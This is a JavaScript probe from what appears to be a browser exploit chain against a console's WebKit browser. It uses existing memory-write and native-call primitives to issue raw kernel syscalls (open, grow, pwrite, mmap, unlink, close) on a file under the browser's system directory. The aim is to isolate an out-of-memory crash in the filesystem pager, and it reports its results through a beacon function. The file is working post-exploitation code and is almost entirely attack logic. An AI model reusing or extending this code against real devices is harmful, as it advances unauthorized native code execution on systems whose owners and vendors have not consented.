// probe267 — isolate probe266's OOM: mmap + unlink + close, NO access.
// If this is clean, the OOM came from faulting the PFS pager on the unlinked
// inode (probe266's write-through / poc_finish read), not from mmap/unlink.
const P267_PATH = '/user/system/webkit/webbrowser/p267_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P267_path = 0, P267_buf = 0;
let P267_fd = -1, P267_mmap = -2, P267_unlink = -2, P267_close = -2;

function P267_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P267_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P267_path = P267_str(P267_PATH);
  P267_buf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(P267_buf + i, 0x42);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P267_path, 0x202, 0x1c0], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    const fdN = P267_prev(1);
    P267_fd = fdN === null ? -1 : Number(fdN);
    return [
      { rax: 480, address: t.syscall_wrapper, args: [P267_fd, 0x2000], tag: 'grow' },
      { rax: 476, address: t.syscall_wrapper, args: [P267_fd, P267_buf, 0x100, 0], tag: 'pw0' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fd = P267_fd;
  return [
    { rax: 477, address: t.syscall_wrapper, args: [0, 0x2000, 3, 1, fd, 0], tag: 'mmap' },
    { rax: 10, address: t.syscall_wrapper, args: [P267_path], tag: 'unlink' },
    { rax: 6, address: t.syscall_wrapper, args: [fd], tag: 'close' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 3; }
function poc_finish() {
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  P267_mmap = g(1); P267_unlink = g(2); P267_close = g(3);
  beacon('P267', `fd=${P267_fd}|mmap=0x${P267_mmap.toString(16)}|unlink=${P267_unlink}|close=${P267_close}`);
}
